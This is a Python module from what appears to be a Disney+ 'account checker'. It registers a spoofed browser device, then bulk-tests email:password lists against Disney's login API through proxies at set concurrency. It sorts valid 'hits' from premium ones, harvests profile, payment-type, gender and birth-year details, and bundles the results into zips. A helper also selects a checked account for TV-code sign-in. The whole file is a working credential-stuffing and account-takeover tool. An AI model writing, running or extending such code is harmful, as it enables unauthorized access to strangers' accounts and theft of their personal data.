"""Disney+ checker (requests-only, no browser).

BAMTech edge GraphQL, proven live 2026-12-15:
  - POST /graph/v1/device/graphql registerDevice (public web
    client key from disneyplus.com bundle) -> device token in
    extensions.sdk.token.accessToken.
  - POST /v1/public/graphql login(email,password) with device
    token. Dummy -> errors code
    idp.error.identity.bad-credentials (real wrong-password
    verdict, no captcha). Live account -> account profiles,
    activeSession.isSubscriber, account token in extensions.
  - POST /v1/public/graphql me{account{attributes,profiles,
    subscriptions{id type bundle startDate expirationDate
    nextRenewalDate status{__typename} source{type provider}
    offer{__typename}},defaultPaymentMethod{__typename}},
    activeSession, identity} + extensions.sdk.session
    (entitlements, features noAds/download, location country,
    homeLocation). Premium = isSubscriber true OR a
    subscription present OR entitlements non-empty. The one
    valid account supplied 2026-12-15 was Free (isSubscriber
    false, subscriptions [], entitlements []), so premium
    subscription sub-fields are parsed defensively / mocked.
  - /idp/login also proven (200 id_token / 401 bad-credentials)
    but GraphQL login is primary (capture in one flow).
TV: disneyplus.com/begin code exists; no GraphQL activation
mutation shape was proven (dummy guesses rejected), so TV
approval is honest tv_not_proven with phone instructions.
Credentials direct/CHECKER_PROXY only, never free pool.
Passwords/tokens never printed or written to results.
"""
from __future__ import annotations

import re

import streamcheck as sc

SERVICE = "Disney+"
EMOJI = "🏰"
CMD = "disney"
TV_CMD = "disneytv"
BULK_CAP = sc.BULK_CAP
BULK_CONCURRENCY = 12  # rocket 2026-12-15, adaptive gate
STOP_VERDICTS = sc.STOP_VERDICTS
MAX_ACCOUNTS_PER_CODE = sc.MAX_ACCOUNTS_PER_CODE
BASE = "https://www.disneyplus.com"
API = "https://disney.api.edge.bamgrid.com"
# Public web client key shipped in the disneyplus.com bundle.
_CLIENT_KEY = ("ZGlzbmV5JmJyb3dzZXImMS4wLjA."
               "Cu56AgSfBTDag5NiRA81oLHkDZfu5L3CKadnefEAY84")
SESSION_COOKIE_NAMES = ()

parse_disney_accounts_detailed = sc.parse_accounts_detailed
decode_qr_image = sc.decode_qr_image
_account_strength = sc.account_strength

_REGISTER_Q = (
    "mutation registerDevice($input: RegisterDeviceInput!) "
    "{ registerDevice(registerDevice: $input) "
    "{ grant { grantType assertion } "
    "activeSession { partnerName profile { id } } } }")
_LOGIN_Q = (
    "mutation login($input: LoginInput!) { login(login: $input) "
    "{ actionGrant account { activeProfile { id } profiles "
    "{ id name attributes { isDefault kidsModeEnabled "
    "avatar { id } parentalControls { isPinProtected } } } } "
    "activeSession { isSubscriber partnerName } "
    "identity { personalInfo { dateOfBirth gender } } } }")
_ME_Q = (
    "query { me { account { id attributes "
    "{ dssIdentityCreatedAt email emailVerified userVerified "
    "consentPreferences { dataElements { name value } } } "
    "profiles { id name attributes { isDefault kidsModeEnabled "
    "avatar { id } parentalControls { isPinProtected } "
    "languagePreferences "
    "{ appLanguage playbackLanguage subtitleLanguage } } } "
    "activeProfile { id name attributes { isDefault "
    "kidsModeEnabled avatar { id } } } subscriptions { id type bundle "
    "startDate expirationDate nextRenewalDate "
    "status { __typename } source { type provider } "
    "offer { __typename } } "
    "defaultPaymentMethod { __typename } } "
    "activeSession { sessionId isSubscriber partnerName "
    "device { id platform } } "
    "identity { personalInfo { dateOfBirth gender } } } }")


def parse_disney_cookies(data, filename=""):
    return []


def extract_disney_code(text):
    if not text:
        return None
    s = str(text).strip()
    m = re.search(r"(?:begin|code)[=/]?([A-Za-z0-9]{6,10})", s, re.I)
    if m and "disney" in s.lower():
        return m.group(1).upper()
    compact = re.sub(r"[\s\-]+", "", s)
    if re.fullmatch(r"[A-Za-z0-9]{6,10}", compact) and \
            any(c.isdigit() for c in compact):
        return compact.upper()
    return None


def _session():
    return sc.make_session(BASE, BASE + "/login")


def _fail(verdict, detail, email=None):
    return {"alive": False, "verdict": verdict, "detail": detail,
            "email": email,
            "capture": {"email_masked": sc.mask_email(email),
                        "checked_at": sc.checked_at()},
            "token": None}


def _gql(s, path, query, variables, token, op=None):
    payload = {"query": query, "variables": variables or {}}
    if op:
        payload["operationName"] = op
    resp = sc.request(
        s, "post", API + path,
        headers={"Authorization": "Bearer " + token,
                 "Content-Type": "application/json"},
        json=payload)
    return resp, sc.resp_json(resp)


def _sdk_token(body):
    sdk = ((body.get("extensions") or {}).get("sdk") or {})
    tok = sdk.get("token") or {}
    return tok.get("accessToken") if isinstance(tok, dict) else None


def _error_code(body):
    for err in body.get("errors") or []:
        if isinstance(err, dict):
            code = (err.get("extensions") or {}).get("code")
            if code:
                return str(code), str(err.get("message") or "")
    return "", ""


_SENSITIVE = {"token", "accesstoken", "refreshtoken", "password",
              "assertion", "grant", "actiongrant", "sessionid",
              "dateofbirth", "email"}


def _flatten(obj, prefix="", out=None, depth=0):
    out = {} if out is None else out
    if depth > 6:
        return out
    if isinstance(obj, dict):
        for k, v in obj.items():
            if str(k).lower() in _SENSITIVE:
                continue
            path = "%s.%s" % (prefix, k) if prefix else str(k)
            if isinstance(v, dict):
                if v:
                    _flatten(v, path, out, depth + 1)
            elif isinstance(v, list):
                if v and all(not isinstance(x, (dict, list))
                             for x in v):
                    out[path] = ", ".join(str(x)[:40]
                                          for x in v[:6])
                elif v:
                    out[path + " (count)"] = len(v)
                    for x in v[:3]:
                        _flatten(x, path, out, depth + 1)
            elif v not in (None, ""):
                out[path] = v if isinstance(
                    v, (bool, int, float)) else str(v)[:80]
    elif isinstance(obj, list):
        for x in obj[:3]:
            _flatten(x, prefix, out, depth + 1)
    return out


def _extra_fields(*bodies):
    """Every remaining scalar from login/me/sdk bodies."""
    extra = {}
    for body in bodies:
        if not isinstance(body, dict):
            continue
        for path, value in _flatten(body).items():
            if path not in extra:
                extra[path] = value
    return dict(list(extra.items())[:60])


def _summary(value):
    if value in (None, "", [], {}):
        return None
    if isinstance(value, bool):
        return value
    if isinstance(value, dict):
        parts = []
        for k, v in value.items():
            if str(k).lower() in _SENSITIVE:
                continue
            if isinstance(v, (dict, list)):
                if v:
                    parts.append("%s: %s" % (
                        k, len(v) if isinstance(v, list)
                        else "yes"))
            elif v not in (None, ""):
                parts.append("%s: %s" % (k, str(v)[:40]))
        return "; ".join(parts)[:200] or "present"
    if isinstance(value, list):
        return len(value)
    return value



def build_capture(email, login_body, me_body, live_check=""):
    login = ((login_body.get("data") or {}).get("login") or {})
    me = ((me_body.get("data") or {}).get("me") or {})
    account = me.get("account") or login.get("account") or {}
    attrs = account.get("attributes") or {}
    session = me.get("activeSession") or \
        login.get("activeSession") or {}
    sdk = ((me_body.get("extensions") or {}).get("sdk") or {})
    sdk_session = sdk.get("session") or {}
    if not sdk_session:
        sdk2 = ((login_body.get("extensions") or {}).get("sdk")
                or {})
        sdk_session = sdk2.get("session") or {}
    subs = [x for x in (account.get("subscriptions") or [])
            if isinstance(x, dict)]
    sub = subs[0] if subs else {}
    entitlements = sdk_session.get("entitlements") or []
    features = sdk_session.get("features") or {}
    location = sdk_session.get("location") or {}
    home = sdk_session.get("homeLocation") or {}
    is_sub = session.get("isSubscriber")
    if is_sub is None:
        is_sub = sdk_session.get("isSubscriber")
    premium = bool(is_sub) or bool(subs) or bool(entitlements)
    profiles = [p for p in (account.get("profiles") or
                            (login.get("account") or {})
                            .get("profiles") or [])
                if isinstance(p, dict)]
    profile_names = ", ".join(
        str(p.get("name")) for p in profiles if p.get("name"))
    kids = sum(1 for p in profiles
               if (p.get("attributes") or {}).get("kidsModeEnabled"))
    pin_locked = sum(
        1 for p in profiles
        if ((p.get("attributes") or {}).get("parentalControls")
            or {}).get("isPinProtected"))
    active_profile = account.get("activeProfile") or {}
    expiry = sc.fmt_date(sub.get("expirationDate"))
    renewal = sc.fmt_date(sub.get("nextRenewalDate"))
    status_obj = sub.get("status") or {}
    source = sub.get("source") or {}
    offer = sub.get("offer") or {}
    payment = account.get("defaultPaymentMethod") or {}
    consent = ((attrs.get("consentPreferences") or {})
               .get("dataElements") or [])
    country = (home.get("countryCode") or
               location.get("countryCode"))
    if not country and consent:
        country = consent[0].get("value")
    bundle = sub.get("bundle")
    ent_text = None
    if entitlements:
        names = []
        for e in entitlements:
            if isinstance(e, dict):
                names.append(str(e.get("name") or e.get("type")
                                 or e.get("id") or "entitlement"))
            else:
                names.append(str(e))
        ent_text = ", ".join(names)
    if premium:
        plan = "Disney+ Premium"
        if bundle:
            plan += " Bundle"
        if features.get("noAds"):
            plan += " (No Ads)"
        elif location.get("adsSupported"):
            plan += " (With Ads)"
    elif account:
        plan = "Free / no subscription"
    else:
        plan = None

    # ---- deep capture (2026-12-15 more-cap) ----
    profile_detail = []
    languages = []
    avatar_ids = []
    for p in profiles:
        pa = p.get("attributes") or {}
        bits = [str(p.get("name") or "?")]
        if pa.get("isDefault"):
            bits.append("default")
        if pa.get("kidsModeEnabled"):
            bits.append("kids")
        if (pa.get("parentalControls") or {}).get(
                "isPinProtected"):
            bits.append("PIN")
        av = (pa.get("avatar") or {}).get("id")
        if av:
            bits.append("avatar %s" % av)
            avatar_ids.append(str(av))
        profile_detail.append(
            bits[0] + (" (%s)" % ", ".join(bits[1:])
                       if len(bits) > 1 else ""))
        lp = pa.get("languagePreferences") or {}
        for lk in ("appLanguage", "playbackLanguage",
                   "subtitleLanguage"):
            if lp.get(lk):
                languages.append("%s=%s" % (lk, lp[lk]))
    personal = ((me.get("identity") or
                 login.get("identity") or {})
                .get("personalInfo") or {})
    dob = str(personal.get("dateOfBirth") or "")
    birth_year = dob[:4] if dob[:4].isdigit() else None
    consent_text = "; ".join(
        "%s=%s" % (c.get("name"), c.get("value"))
        for c in consent if isinstance(c, dict)
        and c.get("name")) or None
    features_text = "; ".join(
        "%s=%s" % kv for kv in sorted(features.items())
        if isinstance(kv[1], (bool, int, float, str))) or None
    sub_detail = _summary(sub) if sub else None
    ent_detail = None
    if entitlements:
        ent_detail = " | ".join(
            str(_summary(e)) for e in entitlements[:4])
    pay_detail = _summary(payment) if payment else None
    extra = _extra_fields(
        {"account": account, "activeSession": session,
         "sdkSession": sdk_session,
         "identity": {"personalInfo": {
             k: v for k, v in personal.items()
             if k != "dateOfBirth"}}})
    cap = {
        "membership": ("Premium" if premium else
                       "Free" if account else None),
        "plan": plan,
        "plan_type": sc.scalar(sub.get("type")),
        "bundle": sc.scalar(bundle) if not isinstance(
            bundle, bool) else ("Yes" if bundle else "No"),
        "subscription_status": (
            sc.scalar(status_obj.get("__typename")) or
            ("Active" if premium else
             "No subscription" if account else None)),
        "is_premium": premium if account else None,
        "is_subscriber": bool(is_sub) if is_sub is not None
            else None,
        "plan_active": bool(premium) if account else None,
        "subscriptions_count": len(subs) if account else None,
        "subscription_id": sc.scalar(sub.get("id")),
        "start_date": sc.fmt_date(sub.get("startDate")),
        "expiry": expiry,
        "next_payment_date": renewal or expiry,
        "days_left": sc.days_left(expiry or renewal),
        "auto_renew": ("Yes" if renewal else None),
        "source_type": sc.scalar(source.get("type")),
        "source_provider": sc.scalar(source.get("provider")),
        "offer": sc.scalar(offer.get("__typename")),
        "entitlements": ent_text,
        "entitlements_count": len(entitlements),
        "ads": ("No Ads" if features.get("noAds") else
                "With Ads" if location.get("adsSupported")
                else None),
        "downloads": features.get("download"),
        "coplay": features.get("coPlay"),
        "price": None, "currency": None,
        "payment_method": sc.scalar(payment.get("__typename")),
        "payment_brand": None, "payment_last4": None,
        "email_masked": sc.mask_email(attrs.get("email") or email),
        "email_verified": attrs.get("emailVerified"),
        "user_verified": attrs.get("userVerified"),
        "country": sc.scalar(country),
        "in_supported_location":
            sdk_session.get("inSupportedLocation"),
        "member_since": sc.fmt_date(
            attrs.get("dssIdentityCreatedAt")),
        "profiles_count": len(profiles) if profiles else None,
        "profile_names": profile_names or None,
        "active_profile": sc.scalar(active_profile.get("name")),
        "kids_profiles": kids if profiles else None,
        "pin_locked_profiles": pin_locked if profiles else None,
        "partner": sc.scalar(session.get("partnerName") or
                             sdk_session.get("partnerName")),
        "device_platform": sc.scalar(
            (session.get("device") or {}).get("platform")),
        "account_id": sc.scalar(account.get("id")),
        "profiles_detail": ", ".join(profile_detail) or None,
        "avatar_ids": ", ".join(avatar_ids) or None,
        "languages": ", ".join(sorted(set(languages))) or None,
        "consent": consent_text,
        "gender": sc.scalar(personal.get("gender")),
        "birth_year": birth_year,
        "features": features_text,
        "location_country": sc.scalar(
            location.get("countryCode")),
        "home_country": sc.scalar(home.get("countryCode")),
        "ads_supported": location.get("adsSupported"),
        "subscription_detail": sub_detail,
        "entitlements_detail": ent_detail,
        "payment_detail": pay_detail,
        "device_id_present": bool(
            (session.get("device") or {}).get("id")),
        "extra_fields": extra,
        "login_route": None,
        "live_check": live_check or None,
        "checked_at": sc.checked_at(),
    }
    return cap


def check_disney_account(email, password, session=None):
    s = session or _session()
    try:
        resp, body = _gql(
            s, "/graph/v1/device/graphql", _REGISTER_Q,
            {"input": {
                "deviceFamily": "browser",
                "applicationRuntime": "chrome",
                "deviceProfile": "windows",
                "deviceLanguage": "en",
                "devicePlatformId": "browser",
                "attributes": {
                    "brand": "N/A", "browserName": "Chrome",
                    "browserVersion": "137",
                    "manufacturer": "N/A",
                    "operatingSystem": "Windows",
                    "operatingSystemVersion": "10"}}},
            _CLIENT_KEY, "registerDevice")
    except Exception as exc:
        verdict = ("network_timeout" if sc._is_timeout(exc)
                   else "network")
        return _fail(verdict,
                     "Disney device register %s — password "
                     "NOT tested." % type(exc).__name__, email)
    device_token = _sdk_token(body)
    if not device_token:
        classified = sc.classify_error(
            SERVICE, resp.status_code, resp.text or "")
        if classified:
            return _fail(classified[0], classified[1], email)
        return _fail("bot_blocked",
                     "Disney device register HTTP %s, no "
                     "device token — password NOT tested."
                     % resp.status_code, email)
    try:
        resp, body = _gql(
            s, "/v1/public/graphql", _LOGIN_Q,
            {"input": {"email": email, "password": password}},
            device_token, "login")
    except Exception as exc:
        verdict = ("network_timeout" if sc._is_timeout(exc)
                   else "network")
        return _fail(verdict,
                     "Disney login %s — password NOT proven "
                     "wrong." % type(exc).__name__, email)
    code, message = _error_code(body)
    login = ((body.get("data") or {}).get("login") or {})
    if not login:
        if "password-reset" in code:
            return _fail("password_reset_required",
                         "Disney password-reset-required — "
                         "account exists, reset needed, "
                         "not premium-proven.", email)
        if "bad-credentials" in code:
            return _fail("wrong_password",
                         "Disney bad-credentials — "
                         "email/password rejected.", email)
        classified = sc.classify_error(
            SERVICE, resp.status_code,
            (resp.text or "") + " " + message)
        if classified:
            return _fail(classified[0], classified[1], email)
        if "captcha" in (code + message).lower() or \
                "challenge" in (code + message).lower():
            return _fail("captcha",
                         "Disney asked for a challenge (%s) — "
                         "password NOT proven wrong." % code,
                         email)
        return _fail("login_rejected",
                     "Disney login HTTP %s %s — not proven "
                     "wrong password."
                     % (resp.status_code, code), email)
    account_token = _sdk_token(body)
    me_body, notes = {}, "login ok"
    if account_token:
        try:
            resp2, me_body = _gql(s, "/v1/public/graphql",
                                  _ME_Q, {}, account_token)
            notes += "; me HTTP %s" % resp2.status_code
        except Exception as exc:
            notes += "; me %s" % type(exc).__name__
    cap = build_capture(email, body, me_body, live_check=notes)
    cap["login_route"] = "BAMTech GraphQL mail:pass"
    return {"alive": True, "verdict": "alive",
            "detail": "Disney+ login ok.",
            "email": email, "capture": cap,
            "token": {"accessToken": account_token}
            if account_token else None}


def check_disney_cookies(cookies, source_name=""):
    return _fail("session_expired",
                 "Disney+ cookie files not supported — "
                 "send mail:pass.")


def try_disney_tv_login(code, accounts, session_factory=None):
    """TV code (disneyplus.com/begin): no activation mutation
    shape proven, so never claim success without explicit
    approval; give the phone route."""
    if not accounts:
        return {"ok": False, "verdict": "no_accounts",
                "detail": "0 checked accounts loaded.",
                "tried": 0, "account": None}
    ordered = sorted(accounts, key=sc.account_strength,
                     reverse=True)[:MAX_ACCOUNTS_PER_CODE]
    return {"ok": False, "verdict": "tv_not_proven",
            "detail": ("Disney+ TV code approval via API is "
                       "not proven yet. Finish on your phone: "
                       "disneyplus.com/begin signed in to the "
                       "checked account, enter the TV code, "
                       "then confirm the TV signed in."),
            "tried": len(ordered), "account": ordered[0]}


CAPTURE_ROWS = [
    ("Membership", "membership"), ("Plan", "plan"),
    ("Plan type", "plan_type"), ("Bundle", "bundle"),
    ("Status", "subscription_status"),
    ("Premium", "is_premium"),
    ("Is subscriber", "is_subscriber"),
    ("Plan active", "plan_active"),
    ("Subscriptions", "subscriptions_count"),
    ("Subscription ID", "subscription_id"),
    ("Start date", "start_date"), ("Expiry", "expiry"),
    ("Next payment date", "next_payment_date"),
    ("Days left", "days_left"), ("Auto-renew", "auto_renew"),
    ("On Hold", "on_hold"),
    ("Source type", "source_type"),
    ("Source provider", "source_provider"),
    ("Offer", "offer"), ("Entitlements", "entitlements"),
    ("Entitlements count", "entitlements_count"),
    ("Ads tier", "ads"), ("Downloads", "downloads"),
    ("GroupWatch", "coplay"), ("Price", "price"),
    ("Currency", "currency"),
    ("Payment", "payment_method"),
    ("Payment brand", "payment_brand"),
    ("Payment last4", "payment_last4"),
    ("Email", "email_masked"),
    ("Email verified", "email_verified"),
    ("User verified", "user_verified"),
    ("Country", "country"),
    ("Supported location", "in_supported_location"),
    ("Member since", "member_since"),
    ("Profiles", "profiles_count"),
    ("Profile names", "profile_names"),
    ("Active profile", "active_profile"),
    ("Kids profiles", "kids_profiles"),
    ("PIN-locked profiles", "pin_locked_profiles"),
    ("Partner", "partner"),
    ("Device platform", "device_platform"),
    ("Profiles detail", "profiles_detail"),
    ("Avatar IDs", "avatar_ids"),
    ("Languages", "languages"), ("Consent", "consent"),
    ("Gender", "gender"), ("Birth year", "birth_year"),
    ("Features", "features"),
    ("Location country", "location_country"),
    ("Home country", "home_country"),
    ("Ads supported", "ads_supported"),
    ("Subscription detail", "subscription_detail"),
    ("Entitlements detail", "entitlements_detail"),
    ("Payment detail", "payment_detail"),
    ("Extra fields", "extra_fields"),
    ("Account ID", "account_id"),
    ("Login route", "login_route"),
    ("Live check", "live_check"), ("Checked at", "checked_at"),
]
_FREE_NA = {"plan_type", "bundle", "subscription_id",
            "start_date", "expiry", "next_payment_date",
            "days_left", "auto_renew", "on_hold", "source_type",
            "source_provider", "offer", "entitlements",
            "price", "currency", "payment_method",
            "payment_brand", "payment_last4"}
_GROUPS = [
    ("Plan", "crown", "👑",
     ("membership", "plan", "plan_type", "bundle",
      "subscription_status", "is_premium", "is_subscriber",
      "plan_active", "subscriptions_count", "subscription_id",
      "start_date", "expiry", "next_payment_date", "days_left",
      "auto_renew", "source_type", "source_provider", "offer",
      "entitlements", "entitlements_count", "ads", "downloads",
      "coplay", "price", "currency", "features",
      "subscription_detail", "entitlements_detail")),
    ("Payment", "card", "💳",
     ("payment_method", "payment_brand", "payment_last4",
      "payment_detail")),
    ("Account", "user", "👤",
     ("email_masked", "email_verified", "user_verified",
      "country", "in_supported_location", "member_since",
      "profiles_count", "profile_names", "active_profile",
      "kids_profiles", "pin_locked_profiles", "partner",
      "device_platform", "account_id", "profiles_detail",
      "avatar_ids", "languages", "consent", "gender",
      "birth_year", "location_country", "home_country",
      "ads_supported", "extra_fields")),
    ("Check", "key", "🔑",
     ("login_route", "live_check", "checked_at")),
]


def plain_capture(cap, mailpass=None):
    return sc.plain_capture(cap, CAPTURE_ROWS, _FREE_NA, mailpass)


def format_disney_card(cap, footer=None):
    return sc.format_card(SERVICE, EMOJI, cap, CAPTURE_ROWS,
                          _GROUPS, _FREE_NA, footer)


def format_disney_failure(verdict, detail):
    return sc.format_failure(SERVICE, EMOJI, verdict, detail, CMD)


def format_disney_progress(done, total, hits=0, premium=0,
                           free=0, failed=0, stage="checking",
                           skipped=0, elapsed_s=None,
                           last_hits=None, bad=None, errors=None,
                                  on_hold=0, expired=0):
    return sc.format_progress(SERVICE, EMOJI, done, total, hits,
                              premium, free, failed, stage,
                              skipped, elapsed_s=elapsed_s,
                              last_hits=last_hits, bad=bad,
                              errors=errors, on_hold=on_hold,
                              expired=expired)


def format_disney_summary(results, total, meta=None, stopped=None):
    return sc.format_summary(SERVICE, EMOJI, TV_CMD, results,
                             total, meta, stopped)


def render_results_file(results, source_name="", meta=None,
                        stopped=None, total=None):
    return sc.render_results(SERVICE, CAPTURE_ROWS, _FREE_NA,
                             results, source_name, meta,
                             stopped, total)


def build_hits_zip(results, source_name=""):
    return sc.build_zip(SERVICE, CAPTURE_ROWS, _FREE_NA,
                        results, source_name)


def build_premium_zip(results, source_name=""):
    return sc.build_premium_zip(SERVICE, CAPTURE_ROWS,
                                _FREE_NA, results, source_name)
